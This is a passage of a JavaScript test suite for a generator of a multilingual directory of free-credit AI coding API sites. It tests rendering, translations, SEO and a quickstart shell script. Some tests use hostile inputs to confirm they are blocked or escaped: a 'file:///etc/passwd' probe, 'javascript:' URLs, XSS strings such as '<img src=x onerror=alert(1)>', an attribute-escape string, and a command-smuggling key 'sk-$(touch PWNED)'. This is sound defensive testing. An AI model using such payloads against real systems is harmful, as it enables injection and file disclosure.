  ]);
  assert.equal(subscriptionPlan(SITE), null);
  assert.equal(renderSubscription(SITE), '');
  assert.equal(creditPlan(GO_SAMPLE).firstDay, null);
  assert.equal(usdTotals([creditPlan(GO_SAMPLE)]).count, 0);
});
test('README 总表的未归档订阅样例直接呈现 $1 月费与三档用量', () => {
  const sites = CATALOG.map((site) => site.id === 'mirasim' ? GO_SAMPLE : site);
  const md = renderReadme({ meta: META, sites, live: LIVE, groups: [], history: HIST });
  const table = overviewTables(md)[0];
  assertValidOverviewTable(table, '订阅样例总表');
  const row = findSiteBlock(md, 'Mirasim');
  assert.match(table, /首日可得 \/ 套餐/);
  assert.ok(row.includes('<b>Go套餐 $1/月</b>'));
  assert.ok(!md.includes('标价 $18'));
  for (const label of ['Kimi K3', '≈130 次', 'GLM 5.3 Flash', '≈1,900 次', 'DS 4.1 Flash', '≈7,800 次', '每 5 小时', '共享额度']) assert.ok(row.includes(label), label);
  assert.ok(!row.includes('需登录查看'));
  assert.ok(!row.includes('自带 Key 免费'));
  assert.ok(row.includes('<a href="https://mirasim.ai/r/go-kx9cd5"><b>查看 Go →</b></a>'));
  const intro = md.slice(0, md.indexOf('## 📚 站点详情'));
  assert.match(intro, /各模型次数不可相加/);
  assert.match(intro, /付费套餐不计入下方免费额度合计/);
  assert.match(intro, /\*\*\$1755\*\*/);
});
test('卡片和详情页使用同一价量区块，免费范围是补充信息', () => {
  const args = { meta: META, sites: [GO_SAMPLE], live: LIVE, css: '', groups: [], history: HIST };
  for (const html of [renderHtml(args), renderSitePage({ ...args, site: GO_SAMPLE })]) {
    assert.ok(html.includes(renderSubscription(GO_SAMPLE)));
    assert.match(html, /Go套餐 \$1\/月/);
    assert.ok(!html.includes('标价 $18'));
    assert.match(html, /≈7,800 次/);
    assert.match(html, /各模型次数不可相加/);
    assert.ok(html.indexOf('class="subscription"') < html.indexOf('<dt>免费范围</dt>'));
    assert.ok(!html.includes('免费注册 Mirasim'));
  }
});
test('横评展示付费月费和窗口用量，不把官方请求量当成免费 Claude 往返次数', () => {
  const html = renderComparePage({ meta: META, sites: [GO_SAMPLE], live: LIVE, css: '' });
  assert.match(html, /Go 月订阅（付费）/);
  assert.match(html, /Go套餐 \$1\/月/);
  assert.ok(!html.includes('标价 $18'));
  assert.match(html, /\$1\/月/);
  assert.match(html, /每 5 小时/);
  assert.match(html, /≈7,800 次/);
  assert.match(html, /各模型次数不可相加/);
  assert.equal(estimateTurns(GO_SAMPLE, TOKEN_SNAP), null);
});
test('订阅区块转义模型名与来源属性，没有标价时不捏造原价', () => {
  const site = { ...GO_SAMPLE, subscription: { ...GO_SAMPLE.subscription, name: '<Go>', listMonthlyUsd: null, sourceUrl: 'https://example.test/?a="b"', estimates: [{ model: '<img src=x>', requests: 130 }] } };
  const html = renderSubscription(site);
  assert.ok(!html.includes('<img src=x>'));
  assert.match(html, /&lt;img src=x&gt;/);
  assert.match(html, /&quot;b&quot;/);
  assert.ok(!html.includes('官网标价'));
});

console.log('安全：出网协议与 Telegram 转义（issue #3 的安全报告）');
let blockedFetchCalls = 0;
const httpJson = await fetchJson('http://example.test/api/status');
const fileProbe = await probeUrl('file:///etc/passwd', {
  fetchImpl: async () => {
    blockedFetchCalls += 1;
    return { status: 200, ok: true };
  },
});

test('sites.json 里的 URL 只允许 https，file: / http: / 垃圾串一律不出网', () => {
  assert.equal(isHttpsUrl('https://example.test/a'), true);
  assert.equal(isHttpsUrl('http://example.test/a'), false);
  assert.equal(isHttpsUrl('file:///etc/passwd'), false);
  assert.equal(isHttpsUrl('javascript:alert(1)'), false);
  assert.equal(isHttpsUrl('//example.test/a'), false);
  assert.equal(isHttpsUrl(''), false);
  assert.equal(isHttpsUrl(null), false);
});
test('非 https 在 fetchJson / probeUrl 里就被挡下，根本不发请求', () => {
  assert.equal(httpJson.ok, false);
  assert.match(httpJson.error, /https/);
  assert.equal(fileProbe.ok, false);
  assert.equal(blockedFetchCalls, 0, '被挡住的 URL 不该真的发出去');
});
test('Telegram 正文把双引号也转义掉，别让人从 href="…" 里逃出去', () => {
  const t = telegramText({
    meta: { title: 'T', pagesUrl: 'https://ok.test/', repoUrl: 'https://ok.test/r" onmouseover="x' },
    events: [],
  });
  assert.match(t, /&quot; onmouseover=&quot;x/, '引号必须变成实体');
  assert.ok(!t.includes('" onmouseover="'), '属性值里不许留活引号');
  assert.equal((t.match(/<a href="/g) ?? []).length, 2, '还是两个链接，没被撑出第三个属性');
});
test('Telegram 正文里的 < > & 照常转义，且不多转 &apos;（Telegram 不认这个实体）', () => {
  const t = telegramText({
    meta: { title: 'A & B', pagesUrl: 'https://ok.test/', repoUrl: 'https://ok.test/r' },
    events: [{ type: 'site_added', text: `<b>x</b> & it's` }],
    icon: () => '🆕',
  });
  assert.match(t, /A &amp; B/);
  assert.match(t, /&lt;b&gt;x&lt;\/b&gt; &amp; it's/);
  assert.ok(!t.includes('&apos;'));
});
test('超过 12 条折成「另有 N 项」，6 小时一次不该把频道刷满', () => {
  const many = Array.from({ length: 15 }, (_, i) => ({ type: 'online', text: `e${i}` }));
  const t = telegramText({
    meta: { title: 'T', pagesUrl: 'https://ok.test/', repoUrl: 'https://ok.test/r' },
    events: many,
    icon: () => '🟢',
  });
  assert.match(t, /另有 3 项/);
  assert.equal((t.match(/^🟢 e\d+$/gm) ?? []).length, 12);
});

console.log('多语言：共享数据、完整翻译、等价页面链接与归档安全');
const TRANSLATIONS = await Promise.all(TRANSLATED_LANGUAGES.map(async (l) =>
  JSON.parse(await readFile(new URL(`../data/locales/${l.id}.json`, import.meta.url), 'utf8')),
));
const ENGLISH = TRANSLATIONS.find((c) => c.locale === 'en');
const I18N_LIVE = { generatedAt: '2026-09-24T04:00:00Z', sites: activeSites(CATALOG).map((s) => ({
  id: s.id, online: true, registerOpen: true, checkinEnabled: true, checkedAt: '2026-09-24T04:00:00Z',
})) };

test('保留简体中文并覆盖全部 16 种语种，不把国别推断当成官方语种榜', () => {
  assert.deepEqual(LANGUAGES.map((l) => l.id), ['zh-CN', 'zh-TW', 'en', 'es', 'pt-BR', 'de', 'fr', 'ja', 'ko', 'hi', 'ar', 'ru', 'uk', 'tr', 'th', 'id']);
  assert.match(ENGLISH.ui.selectionNote, /does not publish an official ranking/);
  assert.match(ENGLISH.ui.selectionNote, /India is multilingual/);
  assert.throws(() => language('xx'), /Unsupported locale/);
});
test('README 语言切换列出全部 16 种语言：主 README 与全部译文统一居中并加粗当前语言', () => {
  const md = renderReadme({ meta: META, sites: CATALOG, live: I18N_LIVE, groups: [], history: HIST });
  const nav = md.split('\n').find((l) => l.includes('<b>简体中文</b>'));
  assert.ok(nav.startsWith('<p align="center">'));
  for (const l of TRANSLATED_LANGUAGES) assert.ok(nav.includes(`<a href="${l.readme}">${l.label}</a>`), l.id);
  for (const catalog of TRANSLATIONS) {
    const own = language(catalog.locale);
    const line = renderLocalizedReadme({ meta: META, sites: CATALOG, live: I18N_LIVE, catalog }).split('\n').find((l) => l.includes(`<b>${own.label}</b>`));
    assert.ok(line && line.startsWith('<p align="center">'), own.id);
    for (const l of LANGUAGES) if (l.id !== own.id) assert.ok(line.includes(`<a href="${l.readme}">${l.label}</a>`), `${own.id} → ${l.id}`);
  }
});
test('阿拉伯语从右往左排：页面与 README 都声明方向，箭头朝左，提示框留在容器外', () => {
  assert.deepEqual(LANGUAGES.filter((l) => l.dir === 'rtl').map((l) => l.id), ['ar']);
  const args = { meta: META, sites: CATALOG, live: I18N_LIVE, css: '' };
  for (const catalog of TRANSLATIONS) {
    const rtl = catalog.locale === 'ar';
    const pages = [renderLocalizedHome({ ...args, catalog }), renderLocalizedSite({ ...args, catalog, site: activeSites(CATALOG)[0] })];
    for (const html of pages) {
      assert.equal(html.includes(' dir="rtl"'), rtl, catalog.locale);
      assert.equal(html.includes(`${catalog.ui.visit} ${rtl ? '←' : '→'}`), true, catalog.locale);
    }
    const md = renderLocalizedReadme({ ...args, catalog });
    assert.equal((md.match(/^<div dir="rtl">$/gm) ?? []).length, rtl ? 2 : 0, catalog.locale);
    assert.equal((md.match(/^<\/div>$/gm) ?? []).length, rtl ? 2 : 0, catalog.locale);
    // GitHub 只渲染顶层的 > [!TIP]，包进 div 会退化成普通引用
    let depth = 0;
    for (const line of md.split('\n')) {
      if (line === '<div dir="rtl">') depth += 1;
      if (line === '</div>') depth -= 1;
      if (line.startsWith('> [!')) assert.equal(depth, 0, catalog.locale);
    }
    assert.equal(depth, 0, catalog.locale);
  }
});
test('译文页的导航与页脚不残留英文或中文的插件入口', () => {
  for (const catalog of TRANSLATIONS) {
    const meta = { ...META, checkinPlugin: { repoUrl: 'https://github.com/panxunying/anyrouter-auto-checkin' } };
    const html = renderLocalizedHome({ meta, sites: CATALOG, live: I18N_LIVE, css: '', catalog });
    assert.equal(html.split(`>${catalog.ui.checkinPlugin}</a>`).length - 1, 2, catalog.locale);
    if (catalog.locale !== 'en') assert.ok(!html.includes('Auto Check-in Extension'), catalog.locale);
    assert.ok(!html.includes('自动签到插件'), catalog.locale);
  }
});
test('缺翻译、少占位符和新增站没翻译时失败，不静默回退', () => {
  const missing = structuredClone(ENGLISH);
  delete missing.ui.closed;
  assert.throws(() => validateCatalog(missing, ENGLISH, CATALOG), /missing\/extra keys/);
  const variable = structuredClone(ENGLISH);
  variable.ui.total = 'Total';
  assert.throws(() => validateCatalog(variable, ENGLISH, CATALOG), /invalid translation ui.total/);
  assert.throws(() => validateCatalog(ENGLISH, ENGLISH, [{ id: 'untranslated' }]), /missing site translation/);
  assert.throws(() => interpolate('{missing}'), /Missing translation variable/);
});
test('语言切换是原生链接，当前语言及目标页明确', () => {
  const nav = languageNav({ locale: 'de', base: '../../../', path: 'sites/flushapi/' });
  assert.equal((nav.match(/<a /g) ?? []).length, 16);
  assert.equal((nav.match(/aria-current="page"/g) ?? []).length, 1);
  for (const l of LANGUAGES) assert.ok(nav.includes(`href="../../../${l.path}sites/flushapi/"`));
});

for (const catalog of TRANSLATIONS) {
  const locale = language(catalog.locale);
  const args = { meta: META, sites: CATALOG, live: I18N_LIVE, css: '', catalog };
  const homepage = renderLocalizedHome(args);
  const readme = renderLocalizedReadme(args);
  test(`${locale.id}：翻译完整，语言元数据和首页 canonical 独立`, () => {
    validateCatalog(catalog, ENGLISH, CATALOG);
    assert.ok(homepage.includes(locale.dir === 'rtl' ? `<html lang="${locale.id}" dir="rtl">` : `<html lang="${locale.id}">`));
    assert.ok(homepage.includes(`<meta property="og:locale" content="${locale.og}">`));
    assert.ok(homepage.includes(`<meta property="og:image" content="${META.pagesUrl}assets/og.png">`));
    assert.ok(homepage.includes(`rel="canonical" href="${META.pagesUrl}${locale.path}"`));
    assert.equal((homepage.match(/<link rel="alternate" hreflang=/g) ?? []).length, 17);
    assert.ok(!/\{(?:providers|count|amount|inviteCode|hours|at)\}/.test(readme + homepage));
    assert.ok(readme.includes('README.md') && readme.includes('> [!TIP]'));
    assert.ok(homepage.indexOf(catalog.ui.submitTitle) < homepage.indexOf(`<h1>`));
    assert.ok(homepage.includes(`href="${META.repoUrl}/issues/new/choose"`) && homepage.includes(`href="${META.repoUrl}/issues"`));
  });
  test(`${locale.id}：用户评分进主表、卡片和详情页，投稿直达模板选择页并附论坛推荐说明`, () => {
    const meta = { ...META, forumUrl: 'https://forum.test/' };
    const [first, second] = activeSites(CATALOG);
    const live = { ...I18N_LIVE, ratings: { at: iso(0), sites: { [first.id]: { stars: 4.5, count: 12 } } } };
    const md = renderLocalizedReadme({ ...args, meta, live });
    const home = renderLocalizedHome({ ...args, meta, live });
    const url = (s) => `https://forum.test/t/site-${s.id}`;
    assert.ok(md.includes(`<a href="${url(first)}">⭐ 4.5 (12)</a>`) && md.includes(`<a href="${url(second)}">${esc(catalog.ui.rate)}</a>`));
    assert.ok(home.includes(`<dt>${catalog.ui.rating}</dt><dd><a href="${url(first)}">⭐ 4.5 (12)</a></dd>`));
    assert.ok(home.includes(`<a href="${url(second)}">${catalog.ui.rate}</a>`));
    assert.match(renderLocalizedSite({ meta, site: first, live, css: '', catalog }), /data-tokenhub="discussion"[^>]*>⭐ 4\.5 \(12\) · /);
    assert.ok(md.includes('](https://forum.test/t/listing)') && home.includes('href="https://forum.test/t/listing"'));
    for (const tbl of overviewTables(md)) assertValidOverviewTable(tbl, `${locale.id} 评分总表`);
    assert.ok(!overviewTables(readme).some((tbl) => tbl.includes(catalog.ui.rating)), '没有配置论坛就没有评分标题');
  });
  test(`${locale.id}：顺序、邀请链接、FAQ 结构化数据和免费额度总计共用源数据`, () => {
    const rawLd = JSON.parse(homepage.match(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/)[1]);
    const listLd = (Array.isArray(rawLd) ? rawLd : [rawLd]).find((x) => x['@type'] === 'ItemList');
    const faqSchema = (Array.isArray(rawLd) ? rawLd : [rawLd]).find((x) => x['@type'] === 'FAQPage');
    assert.deepEqual(listLd.itemListElement.map((item) => item.name), boardOrderedSites(activeSites(CATALOG)).map((site) => site.name));
    assert.equal(listLd.numberOfItems, activeSites(CATALOG).length);
    assert.equal(faqSchema.mainEntity.length, catalog.ui.faq.length);
    assert.ok(readme.includes('$1770') && homepage.includes('$1770'));
    for (const s of activeSites(CATALOG)) {
      assert.ok(readme.includes(s.signupUrl));
      assert.ok(homepage.includes(`href="${s.signupUrl.replace(/&/g, '&amp;')}"`));
    }
    assert.ok(!readme.includes('$600') && !readme.includes('**$300**'));
    assert.ok(readme.includes('≈$300'));
    assert.ok(readme.includes(catalog.ui.points) && readme.includes(catalog.ui.siteUnits));
  });
  test(`${locale.id}：停注划掉额度并移出合计，OAuth-only 不误判`, () => {
    const live = structuredClone(I18N_LIVE);
    live.sites.find((s) => s.id === 'agentrouter').registerOpen = false;
    const html = renderLocalizedHome({ ...args, live });
    assert.ok(html.includes('$1595') && !html.includes('$1770'));
    assert.ok(html.includes('<b class="struck">$175</b>'));
    const md = renderLocalizedReadme({ ...args, live });
    assert.ok(md.includes('~~$175~~'));
    const oauth = renderLocalizedSite({ ...args, site: FLUSHAPI, snap: {
      online: true, registerOpen: true, passwordRegister: false, loginMethods: ['GitHub'], checkinEnabled: true,
    } });
    assert.ok(oauth.includes(interpolate(catalog.ui.oauth, { providers: 'GitHub' })));
    assert.ok(oauth.includes(catalog.ui.checkinUnknown) && !oauth.includes('class="struck"'));
  });
  test(`${locale.id}：订阅窗口与模型数量动态生成，变化不用改十五份译文`, () => {
    const edited = structuredClone(GO_SAMPLE);
    edited.subscription.monthlyUsd = 2;
    edited.subscription.windowHours = 7;
    edited.subscription.estimates[0].requests = 131;
    const html = renderLocalizedSite({ ...args, site: edited });
    assert.ok(html.includes(interpolate(catalog.ui.perMonth, { amount: '$2' })));
    assert.ok(html.includes(interpolate(catalog.ui.window, { hours: 7 })));
    assert.ok(html.includes(interpolate(catalog.ui.requests, { count: '131' })));
    assert.ok(html.includes(catalog.ui.planNote));
    const changed = { ...FLUSHAPI, credits: { ...FLUSHAPI.credits, signup: 16 } };
    assert.ok(renderLocalizedSite({ ...args, site: changed }).includes('$23.5'));
  });
  test(`${locale.id}：旧语言详情覆盖为 noindex，不保留归档站邀请和配置`, () => {
    const archived = { ...FLUSHAPI, archived: { at: '2026-09-24', reason: 'test' } };
    const html = renderLocalizedSite({ ...args, site: archived });
    assert.match(html, /name="robots" content="noindex,follow"/);
    assert.ok(!html.includes(archived.signupUrl));
    assert.ok(!html.includes('$22.5'));
    assert.ok(!html.includes('https://flushapi.fun/v1'));
    const archivedAll = CATALOG.map((s) => ({ ...s, archived: { at: '2026-09-24', reason: 'test' } }));
    assert.doesNotThrow(() => renderLocalizedHome({ ...args, sites: archivedAll }));
  });
  test(`${locale.id}：快照过时与 WAF 明示，按次单价不冒充 token 单价`, () => {
    const snap = { ...I18N_LIVE.sites[0], dataStale: true, probeBlocked: true, staleFrom: '2026-09-20T00:00:00Z',
      models: [{ name: 'test-model', fixedPrice: 0.8, inputPerMTok: 999, outputPerMTok: 999, protocols: ['Anthropic'] }] };
    const html = renderLocalizedSite({ ...args, site: FLUSHAPI, snap });
    assert.ok(html.includes(catalog.ui.blocked));
    assert.ok(html.includes('2026-09-20 00:00 UTC'));
    assert.ok(html.includes('$0.8') && !html.includes('$999'));
    assert.ok(html.includes(`rel="canonical" href="${META.pagesUrl}${locale.path}sites/flushapi/"`));
    assert.ok(html.includes('href="../../../sites/flushapi/"'));
  });
  test(`${locale.id}：翻译与模型内容不能注入 HTML 或提前闭合 JSON-LD`, () => {
    const hostile = structuredClone(catalog);
    hostile.sites[activeSites(CATALOG)[0].id].summary = '<img src=x onerror=alert(1)> </script>';
    const html = renderLocalizedHome({ ...args, catalog: hostile });
    assert.ok(!html.includes('<img src=x'));
    assert.ok(html.includes('&lt;img'));
    assert.doesNotThrow(() => JSON.parse(html.match(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/)[1]));
  });
}

console.log('曝光：热搜问答、llms.txt、IndexNow 与关键词');

const REAL = JSON.parse(await readFile(new URL('../data/sites.json', import.meta.url), 'utf8'));

test('热搜问答排在首页 FAQ 最前面；反引号变 <code>，结构化数据里是纯文本', () => {
  const html = renderHtml({ meta: META, sites: [SITE], live: LIVE, css: '', groups: [], history: HIST });
  const faq = html.slice(html.indexOf('<section id="faq">'));
  const questions = [...faq.matchAll(/<summary>([^<]+)<\/summary>/g)].map((m) => m[1]);
  assert.deepEqual(questions.slice(0, SEARCH_FAQ.length), SEARCH_FAQ.map(([q]) => q));
  assert.ok(questions.includes('Claude Code 报 401？'), '原来的踩坑排查不能丢');
  assert.match(faq, /<code>ANTHROPIC_BASE_URL<\/code>/);
  assert.ok(!faq.includes('`'));
  const ld = jsonLd(html).flat().find((x) => x['@type'] === 'FAQPage').mainEntity;
  assert.equal(ld.length, questions.length);
  assert.ok(ld.every((q) => !q.acceptedAnswer.text.includes('`')));
  assert.equal(faqHtml('用 `a<b`'), '用 <code>a&lt;b</code>');
  assert.deepEqual(plainFaq([['`q`', '`a`']]), [['q', 'a']]);
});
test('README 常见问题带上热搜问答（Markdown 保留反引号），收录区给出指回落地页的徽章', () => {
  const md = renderReadme({ meta: META, sites: [SITE], live: LIVE, groups: [], history: HIST });
  const faq = md.slice(md.indexOf('## ❓ 常见问题'), md.indexOf('## 🤝 收录新的福利站'));
  for (const [q] of SEARCH_FAQ) assert.ok(faq.includes(`<details><summary><b>${q}</b></summary>`), q);
  assert.ok(faq.includes('`ANTHROPIC_BASE_URL`'));
  assert.ok(faq.indexOf(SEARCH_FAQ[0][0]) < faq.indexOf('注册完为什么看不到额度？'));
  assert.equal(faqMarkdown([['问', '答']]).join('\n'), '<details><summary><b>问</b></summary>\n\n答\n\n</details>\n');
  const badge = listedBadge(META);
  assert.equal(badge.pages, META.pagesUrl);
  assert.ok(md.includes(badge.html));
  assert.match(badge.html, /^<a href="https:\/\/panxunying\.github\.io\/ai-coding-welfare\/"><img src="https:\/\/img\.shields\.io\/badge\/[^"]+" alt="已收录于 AI Coding 福利站导航"><\/a>$/);
});
test('站点详情页标题接住「xx 注册 / 邀请码 / 免费额度」这类搜索', () => {
  const html = renderSitePage({ meta: META, site: SITE, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] });
  assert.match(html, /<title>Demo 站 注册入口 \/ 邀请码 \/ 免费额度 \/ Claude Code \/ Codex 配置 — AI Coding 福利站导航<\/title>/);
});
test('副标题自带句号时，详情页摘要不出现「。。」', () => {
  const noCredits = { ...SITE, subtitle: '有 Claude 官转。', credits: { note: '额度以站内公告为准' } };
  const html = renderSitePage({ meta: META, site: noCredits, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] });
  const desc = html.match(/<meta name="description" content="([^"]*)"/)[1];
  assert.ok(desc.startsWith('Demo 站：有 Claude 官转。含实时在线状态'), desc);
  assert.ok(!desc.includes('。。'));
});
test('llms.txt：只列在架站点、链到详情页，停注与探测异常要标出来，Markdown 不被站名弄坏', () => {
  const shut = { ...SITE, id: 'shut', name: '停注 [站]', subtitle: '第一行\n第二行' };
  const live = { ...ARCHIVED_LIVE, sites: [...ARCHIVED_LIVE.sites, { ...SHUT_SNAP, id: 'shut', online: false }] };
  const txt = renderLlmsTxt({ meta: META, sites: [SITE, shut, ARCHIVED], live });
  assert.ok(txt.startsWith('# AI Coding 福利站导航\n\n> 免费额度合集。当前收录 2 个在架站点'));
  assert.ok(txt.includes(`- [Demo 站](${META.pagesUrl}sites/demo/): 注册送额度的示例站\n`));
  assert.ok(txt.includes(`- [停注 站](${META.pagesUrl}sites/shut/): 第一行 第二行（最近一次探测异常；站点自报暂停新用户注册）`));
  assert.ok(!txt.includes(ARCHIVED.name) && !txt.includes('sites/retired/'), '归档站不进 llms.txt');
  assert.ok(txt.includes(`- [English](${META.pagesUrl}en/)`));
  assert.ok(txt.includes(`(${META.pagesUrl}compare/)`) && txt.includes(`(${META.pagesUrl}feed.xml)`));
});
test('IndexNow：密钥格式、密钥文件、只提交落地页目录下的地址', () => {
  const meta = { ...META, indexNowKey: '0123456789abcdef' };
  assert.equal(validKey('0123456789abcdef'), true);
  assert.equal(validKey('short'), false);
  assert.equal(validKey('has space 12345'), false);
  assert.equal(validKey(undefined), false);
  assert.deepEqual(keyFile(meta), { path: '0123456789abcdef.txt', content: '0123456789abcdef' });
  assert.equal(keyFile(META), null);
  const xml = `<urlset><url><loc>${META.pagesUrl}</loc></url><url><loc> ${META.pagesUrl}sites/demo/ </loc></url>` +
    `<url><loc>${META.pagesUrl}</loc></url><url><loc>https://panxunying.github.io/other/</loc></url><url><loc>${META.pagesUrl}?a=1&amp;b=2</loc></url></urlset>`;
  const urls = sitemapUrls(xml);
  assert.equal(urls[1], `${META.pagesUrl}sites/demo/`);
  assert.equal(urls[4], `${META.pagesUrl}?a=1&b=2`);
  const payload = indexNowPayload({ meta, urls });
  assert.deepEqual(payload, {
    host: 'panxunying.github.io',
    key: '0123456789abcdef',
    keyLocation: `${META.pagesUrl}0123456789abcdef.txt`,
    urlList: [META.pagesUrl, `${META.pagesUrl}sites/demo/`, `${META.pagesUrl}?a=1&b=2`],
  });
  assert.equal(indexNowPayload({ meta: META, urls }), null, '没配密钥就不提交');
  assert.equal(indexNowPayload({ meta, urls: ['https://panxunying.github.io/other/'] }), null, '没有本站地址就不提交');
  assert.equal(indexNowPayload({ meta: { ...meta, pagesUrl: 'http://insecure.test/' }, urls: ['http://insecure.test/'] }), null);
});
test('线上数据：关键词不能带已归档站点的名字，IndexNow 密钥合法', () => {
  const keywords = REAL.meta.keywords.join(' ').toLowerCase();
  const stale = archivedSites(REAL.sites).filter((s) => keywords.includes(s.name.toLowerCase()));
  assert.deepEqual(stale.map((s) => s.name), [], '归档站的名字还挂在关键词里，会把搜索流量引到已停用的站');
  assert.equal(new Set(REAL.meta.keywords).size, REAL.meta.keywords.length, '关键词有重复');
  assert.ok(validKey(REAL.meta.indexNowKey));
  assert.ok(sitemapUrls(`<loc>${REAL.meta.pagesUrl}</loc>`).length === 1 && indexNowPayload({ meta: REAL.meta, urls: [REAL.meta.pagesUrl] }));
});

// ──────────────────────────────────────────────────────────────────────
// 一键配置脚本：写进用户 rc 文件的东西，错一个字就是 Claude Code 连不上
// ──────────────────────────────────────────────────────────────────────

console.log('quickstart：一键配置脚本');

const QS_SH = await readFile(new URL('./quickstart.sh', import.meta.url), 'utf8');
const QS_PS1 = await readFile(new URL('./quickstart.ps1', import.meta.url));
// 在临时 HOME 里真跑一遍 bash 脚本：站名带空格、换站重跑、危险字符的 Key
const HAS_BASH = !spawnSync('bash', ['--version']).error;
const QS_HOME = await mkdtemp(path.join(os.tmpdir(), 'acw-quickstart-'));
await mkdir(path.join(QS_HOME, 'scripts'));
await mkdir(path.join(QS_HOME, 'data'));
await writeFile(path.join(QS_HOME, 'scripts', 'quickstart.sh'), QS_SH);
await writeFile(path.join(QS_HOME, 'data', 'sites.json'), JSON.stringify({ sites: [
  { id: 'ar', name: 'AgentRouter', subtitle: 'a', endpoints: { anthropic: 'https://ar.example' }, signupUrl: 'https://ar.example/r' },
  { id: 'kk', name: 'KKtoken AI', subtitle: '站名带空格', endpoints: { anthropic: 'https://kk.example' }, signupUrl: 'https://kk.example/sign-up' },
] }));
await writeFile(path.join(QS_HOME, 'data', 'live.json'), JSON.stringify({ sites: [{ id: 'kk', defaults: { claude: 'claude-opus-5' } }] }));
await writeFile(path.join(QS_HOME, '.zshrc'), 'alias ll="ls -l"\n');
// LC_ALL 用 UTF-8：「$RC，」那个崩溃只在 UTF-8 locale 下出现，C locale 测不出来
const runQs = (input) => spawnSync('bash', [path.join(QS_HOME, 'scripts', 'quickstart.sh')], {
  input, encoding: 'utf8', env: { ...process.env, HOME: QS_HOME, SHELL: '/bin/zsh', LC_ALL: 'en_US.UTF-8' },
});
const qsRuns = HAS_BASH
  ? [runQs('2\nsk-test-1111aaaa\n\ny\n'), runQs('2\nsk-test-2222bbbb\n\ny\n'), runQs('9\n'), runQs('1\nsk-$(touch PWNED)\n\ny\n')]
  : [];
const qsRc = HAS_BASH ? await readFile(path.join(QS_HOME, '.zshrc'), 'utf8') : '';
const qsPwned = HAS_BASH && (await readdir(QS_HOME)).includes('PWNED');
await rm(QS_HOME, { recursive: true, force: true });

test('quickstart.ps1 带 UTF-8 BOM：Windows PowerShell 5.1 读无 BOM 的脚本按 GBK 解析，中文全乱码', () => {
  assert.deepEqual([...QS_PS1.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
});
test('quickstart.sh 里 $变量 后面不能直接跟中文：bash 3.2 在 UTF-8 下会把半个汉字吃进变量名', () => {
  assert.deepEqual(QS_SH.split('\n').filter((l) => /\$[A-Za-z_]\w*[^\x00-\x7f]/.test(l)), []);
});
if (HAS_BASH) {
  const [first, second, badIndex, badKey] = qsRuns;
  test('站名带空格（KKtoken AI）时 Base URL 和模型名不错位，且正常退出', () => {
    assert.equal(first.status, 0, first.stderr);
    assert.match(first.stdout, /ANTHROPIC_BASE_URL="https:\/\/kk\.example"/);
    assert.match(first.stdout, /ANTHROPIC_MODEL="claude-opus-5"/);
    assert.ok(!first.stdout.includes('sk-test-1111aaaa'), '屏幕上的 Key 要打码');
  });
  test('重跑只替换脚本自己写的配置块：不叠出两份，旧 Key 不留在 rc 里，用户自己的配置不动', () => {
    assert.equal(second.status, 0, second.stderr);
    assert.equal(qsRc.match(/^# >>> ai-coding-welfare/gm)?.length, 1);
    assert.ok(qsRc.includes('sk-test-2222bbbb') && !qsRc.includes('sk-test-1111aaaa'));
    assert.ok(qsRc.startsWith('alias ll="ls -l"\n\n# >>> ai-coding-welfare: KKtoken AI >>>\n'));
  });
  test('编号无效直接退出；Key 带 $( ) 这类字符拒绝写入 rc（写进去每开一次终端就执行一次）', () => {
    assert.notEqual(badIndex.status, 0);
    assert.match(badIndex.stderr, /编号无效/);
    assert.notEqual(badKey.status, 0);
    assert.match(badKey.stdout, /Key 里有空格、引号/);
    assert.ok(!qsRc.includes('PWNED'), '危险 Key 不能落进 rc 文件');
    assert.equal(qsPwned, false);
  });
} else {
  console.log('  · 没有 bash，跳过 quickstart.sh 的实跑用例');
}

console.log('生态联动：国内镜像、自动签到扩展与 B 站互链');
test('生态联动信息同时渲染进 README、首页与支持自动签到的站点详情页，缺省配置时安静降级', () => {
  const ecoMeta = {
    ...META,
    mirrorUrl: 'https://ai.6659993.xyz/',
    bilibili: { name: '做题好恶心', spaceUrl: 'https://space.bilibili.com/430355212', videoUrl: 'https://www.bilibili.com/video/BV152kZzLEPM/' },
    checkinPlugin: {
      name: 'AnyRouter & 多站自动签到',
      version: '2.1.1',
      repoUrl: 'https://github.com/panxunying/anyrouter-auto-checkin',
      releaseUrl: 'https://github.com/panxunying/anyrouter-auto-checkin/releases/latest',
      downloadPath: 'assets/anyrouter-auto-checkin.zip',
      siteIds: ['demo'],
    },
  };
  const live = { generatedAt: iso(0), sites: [{ id: 'demo', online: true, registerOpen: true }] };
  const md = renderReadme({ meta: ecoMeta, sites: [SITE], live, groups: [], history: HIST });
  assert.ok(md.includes('https://ai.6659993.xyz/'), 'README 应包含国内直连镜像链接');
  assert.ok(md.includes('https://github.com/panxunying/anyrouter-auto-checkin'), 'README 应包含自动签到插件仓库');
  assert.ok(md.includes('https://ai.6659993.xyz/assets/anyrouter-auto-checkin.zip'), 'README 应包含镜像站免梯子直连 ZIP');
  assert.ok(md.includes('https://space.bilibili.com/430355212'), 'README 应包含 B 站主页');
  assert.ok(md.includes('支持自动签到'), 'README 中支持自动签到的站点应展示提示');

  const html = renderHtml({ meta: ecoMeta, sites: [SITE], live, css: '', groups: [], history: HIST });
  assert.ok(html.includes('id="checkin-plugin"'), '首页应渲染生态联动区块');
  assert.ok(html.includes('href="assets/anyrouter-auto-checkin.zip"'), '首页应使用相对路径提供免梯子 ZIP 下载');
  assert.ok(html.includes('https://space.bilibili.com/430355212'), '首页应包含 B 站主页入口');
  assert.ok(html.includes('🤖 支持自动签到'), '支持自动签到的站点卡片应带徽章');

  const siteHtml = renderSitePage({ meta: ecoMeta, site: SITE, snap: FIXED_SNAP, live, css: '', history: HIST, siblings: [] });
  assert.ok(siteHtml.includes('href="../../assets/anyrouter-auto-checkin.zip"'), '站点详情页应提供相对路径 ZIP 下载');

  const plainHtml = renderHtml({ meta: META, sites: [SITE], live, css: '', groups: [], history: HIST });
  assert.ok(!plainHtml.includes('id="checkin-plugin"'), '未配置生态字段时应安静降级不渲染空区块');
});

test('全部 15 个非简体中文语种与中文版结构全量对齐：生态块、自动签到、代码块、FAQ 与无残留中文', () => {
  const ecoLive = {
    generatedAt: iso(0),
    sites: activeSites(REAL.sites).map((s) => ({
      id: s.id,
      online: true,
      registerOpen: true,
      checkinEnabled: true,
